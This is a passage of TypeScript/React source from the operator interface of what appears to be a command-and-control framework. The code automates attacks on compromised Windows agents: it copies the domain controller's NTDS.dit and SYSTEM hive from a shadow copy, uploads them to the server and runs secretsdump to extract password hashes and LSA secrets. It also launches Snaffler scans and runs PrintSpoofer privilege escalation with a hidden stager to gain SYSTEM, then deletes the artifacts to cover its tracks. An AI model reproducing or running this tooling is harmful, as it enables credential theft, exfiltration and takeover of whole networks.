                  throw new Error("Not a Domain Controller — NTDS\\Parameters registry key not found");
                }
                const ntdsPath = regResult.result.trim();
                if (!ntdsPath) {
                  throw new Error("NTDS path is empty — not a Domain Controller");
                }
                addToast(`NTDS dump: found ${ntdsPath}`, "info");

                // Step 2: Run dump command (VSS + copy)
                addToast("NTDS dump: creating shadow copy...", "info");
                const finalCmd = dumpCmd
                  .replace(/\{NTDS_PATH\}/gi, ntdsPath)
                  .replace(/\{NTDS\}/gi, tempPaths.ntds)
                  .replace(/\{SYSTEM\}/gi, tempPaths.system);
                const dumpJob = await client.enqueue(agent.id, finalCmd);
                const dumpResult = await waitForJob(dumpJob.id, jobTimeout);
                if (dumpResult.ok === false) {
                  throw new Error(`Dump failed: ${dumpResult.result || "unknown"}`);
                }

                // Step 2b: Verify both files were created
                const ntdsVerifyCmd = `$n=(Get-Item '${tempPaths.ntds}' -ErrorAction Stop).Length;$s=(Get-Item '${tempPaths.system}' -ErrorAction Stop).Length;if($n -lt 1MB){throw "ntds.dit too small ($n bytes)"};if($s -lt 1KB){throw "SYSTEM hive too small ($s bytes)"};"ntds.dit=$n SYSTEM=$s"`;
                const ntdsVerifyJob = await client.enqueue(agent.id, ntdsVerifyCmd);
                const ntdsVerifyResult = await waitForJob(ntdsVerifyJob.id, jobTimeout);
                if (ntdsVerifyResult.ok === false) {
                  throw new Error(`NTDS file verification failed: ${ntdsVerifyResult.result || "files may not have been copied from shadow"}`);
                }
                addToast(`NTDS dump: files copied (${ntdsVerifyResult.result})`, "info");

                // Step 3: Compress both files
                addToast("NTDS dump: compressing...", "info");
                const ntdsGz = ntdsGzPath(tempPaths.ntds);
                const sysGz = ntdsGzPath(tempPaths.system);
                const gzJobs = await Promise.all([
                  client.enqueue(agent.id, buildGzipCommand(tempPaths.ntds, ntdsGz)),
                  client.enqueue(agent.id, buildGzipCommand(tempPaths.system, sysGz)),
                ]);
                const gzResults = await Promise.all(
                  gzJobs.map((j) => waitForJob(j.id, jobTimeout)),
                );
                for (const r of gzResults) {
                  if (r.ok === false) {
                    throw new Error(`Compress failed: ${r.result || "unknown"}`);
                  }
                }

                // Step 4: Upload both compressed files
                addToast("NTDS dump: uploading...", "info");
                const ulJobs = await Promise.all([
                  client.enqueue(agent.id, `__upload__ ${ntdsGz}`),
                  client.enqueue(agent.id, `__upload__ ${sysGz}`),
                ]);
                const ulResults = await Promise.all(
                  ulJobs.map((j) => waitForJob(j.id, jobTimeout)),
                );
                for (const r of ulResults) {
                  if (r.ok === false) {
                    throw new Error(`Upload failed: ${r.result || "unknown"}`);
                  }
                }

                // Step 5: Cleanup temp files on agent
                for (const p of [tempPaths.ntds, tempPaths.system, ntdsGz, sysGz]) {
                  client.enqueue(agent.id, buildCleanupCommand(p)).catch(() => {});
                }

                // Step 6: Run secretsdump on server
                addToast("NTDS dump: running secretsdump...", "info");
                const ntdsFilename = ntdsGz.replace(/^.*[\\\/]/, "");
                const sysFilename = sysGz.replace(/^.*[\\\/]/, "");
                const sdResult = await client.ntdsdump(ntdsFilename, sysFilename);

                // Step 7: Parse and display (same format as SAM)
                const entries = parseSecretsDump(sdResult.output);
                const dcc2Entries = parseDcc2(sdResult.output);
                const lsaSecrets = parseLsaSecrets(sdResult.output);
                addSamDumpResult({
                  agentId: agent.id,
                  agentLabel: label,
                  entries,
                  dcc2Entries,
                  lsaSecrets,
                  raw: sdResult.output,
                  timestamp: new Date().toISOString(),
                });
                const parts: string[] = [`${entries.length} hashes`];
                if (dcc2Entries.length > 0) parts.push(`${dcc2Entries.length} cached`);
                if (lsaSecrets.length > 0) parts.push(`${lsaSecrets.length} LSA`);
                const summary = parts.join(", ");
                addEvent("job_done", `NTDS dump completed for ${label}: ${summary}`);
                addToast(`NTDS dump complete: ${summary}`, "success");
              } catch (err) {
                const msg = err instanceof Error ? err.message : String(err);
                addToast(`NTDS dump failed: ${msg}`, "error");
                addEvent("error", `NTDS dump failed for ${label}: ${msg}`);
                try {
                  const cleanupClient = new ParadigmClient(serverUrl, token);
                  for (const p of [tempPaths.ntds, tempPaths.system, ntdsGzPath(tempPaths.ntds), ntdsGzPath(tempPaths.system)]) {
                    cleanupClient.enqueue(agent.id, buildCleanupCommand(p)).catch(() => {});
                  }
                } catch { /* best effort */ }
              } finally {
                activeNtdsDumps.delete(agent.id);
              }
            }}
            onClose={() => setDumpNtdsAgent(null)}
          />
        );
      })()}

      {/* Snaffler scan dialog */}
      {snafflerScanAgent && (() => {
        const agent = agents.find((a) => a.id === snafflerScanAgent);
        return agent ? (
          <SnafflerScanDialog
            defaultPath={agent.cwd || "C:\\"}
            onStart={(config) => {
              const label = `${agent.username}@${agent.hostname}`;
              runSnafflerScan(agent.id, label, config, serverUrl, token).catch(() => {});
            }}
            onClose={() => setSnafflerScanAgent(null)}
          />
        ) : null;
      })()}

      {/* PrintSpoofer privesc dialog */}
      {printSpooferAgent && (() => {
        const agent = agents.find((a) => a.id === printSpooferAgent);
        if (!agent) return null;
        const defaultLid = agent.listener_id || (listeners.length > 0 ? listeners[0].id : "");
        return (
          <PrintSpooferDialog
            listeners={listeners.map((l) => ({ id: l.id, name: l.name }))}
            defaultListenerId={defaultLid}
            onConfirm={async (config: PrintSpooferConfig) => {
              if (activePrivescs.has(agent.id)) {
                addToast("PrintSpoofer already running for this agent", "error");
                return;
              }
              activePrivescs.add(agent.id);
              setPrintSpooferAgent(null);
              const { addEvent } = useEventStore.getState();
              const label = `${agent.username}@${agent.hostname}`;
              const jobTimeout = config.timeout * 1000;

              try {
                const client = new ParadigmClient(serverUrl, token);

                // ── Step 1: Pre-flight — check SeImpersonatePrivilege ──
                addToast("PrintSpoofer: checking privileges...", "info");
                addEvent("job_queued", `PrintSpoofer privesc started for ${label}`);

                const privJob = await client.enqueue(agent.id, "whoami /priv");
                const privResult = await waitForJob(privJob.id, jobTimeout);
                if (!privResult.ok) throw new Error("whoami /priv failed");
                const privOutput = (privResult.result || "").toLowerCase();
                const privLine = privOutput.split(/\r?\n/).find((l: string) => l.includes("seimpersonateprivilege"));
                if (!privLine) throw new Error("SeImpersonatePrivilege not available on this agent");
                if (/disabled/i.test(privLine)) throw new Error("SeImpersonatePrivilege is present but Disabled — run as a service account or SYSTEM");

                // ── Step 2: Pre-flight — check Spooler service ──
                addToast("PrintSpoofer: checking Print Spooler...", "info");
                const spoolerJob = await client.enqueue(agent.id, "(Get-Service Spooler).Status");
                const spoolerResult = await waitForJob(spoolerJob.id, jobTimeout);
                if (!spoolerResult.ok || !(spoolerResult.result || "").toLowerCase().includes("running")) {
                  throw new Error("Print Spooler service is not running");
                }

                // ── Step 3: Get stager command for SYSTEM payload ──
                const stagerInfo = await client.getStager(config.listenerId);
                const stagerCmd = stagerInfo.encoded_command;
                if (!stagerCmd) throw new Error("Could not get stager command from listener");

                // Write stager to a temp .bat so PrintSpoofer can invoke it without quoting issues
                // PrintSpoofer runs: cmd.exe /c <stagerBat>, which executes the powershell stager inside
                const hex = Math.random().toString(16).substring(2, 10);
                const stagerBat = `${config.tempDir}\\${hex}.privesc-.bat`;
                const escapedStagerCmd = stagerCmd.replace(/'/g, "''");
                const writeStagerJob = await client.enqueue(agent.id, `[IO.File]::WriteAllText('${stagerBat}', '${escapedStagerCmd}')`);
                const writeStagerResult = await waitForJob(writeStagerJob.id, jobTimeout);
                if (writeStagerResult.ok === false) throw new Error("Failed to write stager: " + (writeStagerResult.result || ""));

                // Track all artifacts written to target for cleanup
                const artifacts: string[] = [stagerBat];
                const samplePath = `${config.tempDir}\\SpoolSample.exe`;
                const spooferPath = `${config.tempDir}\\PrintSpooferLocal.exe`;

                const toB64 = (buf: ArrayBuffer) => {
                  const bytes = new Uint8Array(buf);
                  let bin = "";
                  for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
                  return btoa(bin);
                };

                try {
                  if (config.method === "memory") {
                    // ── In-memory: IEX the PS1 loaders ──
                    addToast("PrintSpoofer: loading scripts in memory...", "info");
                    const scripts = await client.getPrintSpooferScripts();

                    // IEX PrintSpooferLocal loader (lightweight .NET assembly, safe for agent process)
                    const iexSpoofer = await client.enqueue(agent.id, scripts["Invoke-PrintSpooferLocal.ps1"]);
                    const iexSpooferResult = await waitForJob(iexSpoofer.id, jobTimeout);
                    if (iexSpooferResult.ok === false) throw new Error("Failed to load Invoke-PrintSpooferLocal: " + (iexSpooferResult.result || ""));

                    // Start pipe server in a background runspace (NOT Start-Job which spawns a new process
                    // that doesn't have the loaded .NET assembly). Runspace shares the AppDomain.
                    addToast("PrintSpoofer: starting pipe server...", "info");
                    const pipeCmd = [
                      `Invoke-PrintSpooferLocal "-h"`,  // trigger assembly load
                      `$rs=[runspacefactory]::CreateRunspace();$rs.Open()`,
                      `$ps=[powershell]::Create();$ps.Runspace=$rs`,
                      `$ps.AddScript('[PrintSpooferLocal.Program]::Main(@("--pipe","${config.pipeName}","--cmd","${stagerBat}"))')`,
                      `$null=$ps.BeginInvoke()`,
                    ].join("; ");
                    const pipeJob = await client.enqueue(agent.id, pipeCmd);
                    await waitForJob(pipeJob.id, jobTimeout);

                    // Brief pause for pipe to be ready
                    await new Promise((r) => setTimeout(r, 2000));

                    // Trigger: use on-disk SpoolSample.exe even in "memory" mode.
                    // Invoke-SpoolSample uses sRDI (reflective DLL injection + shellcode execution)
                    // which corrupts the agent's process memory and kills the beacon.
                    // SpoolSample.exe is a tiny one-shot trigger that exits instantly.
                    addToast("PrintSpoofer: uploading trigger...", "info");
                    const sampleResp = await fetch(client.getPrintSpooferExeUrl("SpoolSample.exe"), {
                      headers: { Authorization: `Bearer ${token}` },
                    });
                    if (!sampleResp.ok) throw new Error("Failed to fetch SpoolSample.exe from server");
                    const sampleBuf = await sampleResp.arrayBuffer();
                    const dlTrigger = await client.enqueue(agent.id, buildUploadCommand(samplePath, toB64(sampleBuf)));
                    await waitForJob(dlTrigger.id, jobTimeout);
                    artifacts.push(samplePath);

                    addToast("PrintSpoofer: triggering spooler coercion...", "info");
                    const hostname = agent.hostname || "localhost";
                    // Extract the unique pipe name: \\.\pipe\NAME\pipe\spoolss → pipe/NAME
                    // The Spooler appends \pipe\spoolss itself when connecting back
                    const pipeParts = config.pipeName.replace("\\\\.\\pipe\\", "").replace(/\\pipe\\spoolss$/i, "");
                    const capturePipe = `pipe/${pipeParts}`;
                    const triggerCmd = `Start-Process '${samplePath}' -ArgumentList '${hostname}','${hostname}/${capturePipe}' -WindowStyle Hidden`;
                    const triggerJob = await client.enqueue(agent.id, triggerCmd);
                    await waitForJob(triggerJob.id, jobTimeout);

                  } else {
                    // ── On-disk: fetch EXEs via API, push to agent via base64 ──
                    addToast("PrintSpoofer: uploading binaries to target...", "info");

                    // Fetch EXEs from server (operator-side), then push to agent
                    const [spooferResp, sampleResp] = await Promise.all([
                      fetch(client.getPrintSpooferExeUrl("PrintSpooferLocal.exe"), {
                        headers: { Authorization: `Bearer ${token}` },
                      }),
                      fetch(client.getPrintSpooferExeUrl("SpoolSample.exe"), {
                        headers: { Authorization: `Bearer ${token}` },
                      }),
                    ]);
                    if (!spooferResp.ok || !sampleResp.ok) throw new Error("Failed to fetch PrintSpoofer EXEs from server");
                    const [spooferBuf, sampleBuf] = await Promise.all([spooferResp.arrayBuffer(), sampleResp.arrayBuffer()]);
                    const dl1 = await client.enqueue(agent.id, buildUploadCommand(spooferPath, toB64(spooferBuf)));
                    const dl2 = await client.enqueue(agent.id, buildUploadCommand(samplePath, toB64(sampleBuf)));
                    await Promise.all([waitForJob(dl1.id, jobTimeout), waitForJob(dl2.id, jobTimeout)]);
                    artifacts.push(spooferPath, samplePath);

                    // Start pipe server (--cmd points to the .bat)
                    addToast("PrintSpoofer: starting pipe server...", "info");
                    const startCmd = `Start-Process '${spooferPath}' -ArgumentList '--pipe','${config.pipeName}','--cmd','${stagerBat}' -WindowStyle Hidden`;
                    const startJob = await client.enqueue(agent.id, startCmd);
                    await waitForJob(startJob.id, jobTimeout);

                    // Brief pause for pipe
                    await new Promise((r) => setTimeout(r, 2000));

                    // Trigger coercion
                    addToast("PrintSpoofer: triggering spooler coercion...", "info");
                    const hostname = agent.hostname || "localhost";
                    // Extract the unique pipe name: \\.\pipe\NAME\pipe\spoolss → pipe/NAME
                    // The Spooler appends \pipe\spoolss itself when connecting back
                    const pipeParts = config.pipeName.replace("\\\\.\\pipe\\", "").replace(/\\pipe\\spoolss$/i, "");
                    const capturePipe = `pipe/${pipeParts}`;
                    const triggerCmd = `Start-Process '${samplePath}' -ArgumentList '${hostname}','${hostname}/${capturePipe}' -WindowStyle Hidden`;
                    const triggerJob = await client.enqueue(agent.id, triggerCmd);
                    await waitForJob(triggerJob.id, jobTimeout);
                  }
                } finally {
                  // Cleanup ALL artifacts after 60s — covers both success and error paths.
                  // Must wait for: SpoolSample trigger (instant) + SYSTEM pipe connect (seconds)
                  // + PrintSpoofer impersonate + cmd.exe /c .bat (seconds) + stager spawn (seconds)
                  const artifactList = artifacts.map((a) => `'${a}'`).join(",");
                  setTimeout(() => {
                    const cleanupClient = new ParadigmClient(serverUrl, token);
                    cleanupClient.enqueue(agent.id, `Remove-Item ${artifactList} -Force -EA SilentlyContinue`).catch(() => {});
                  }, 60000);
                }

                addToast("PrintSpoofer: coercion triggered — waiting for SYSTEM agent...", "success");
                addEvent("job_done", `PrintSpoofer privesc triggered for ${label} — SYSTEM agent should appear shortly`);

              } catch (err) {
                const msg = err instanceof Error ? err.message : String(err);
                addToast(`PrintSpoofer failed: ${msg}`, "error");
                addEvent("error", `PrintSpoofer failed for ${label}: ${msg}`);
              } finally {
                activePrivescs.delete(agent.id);
              }
            }}
            onClose={() => setPrintSpooferAgent(null)}
          />
        );
      })()}
    </div>
  );
}
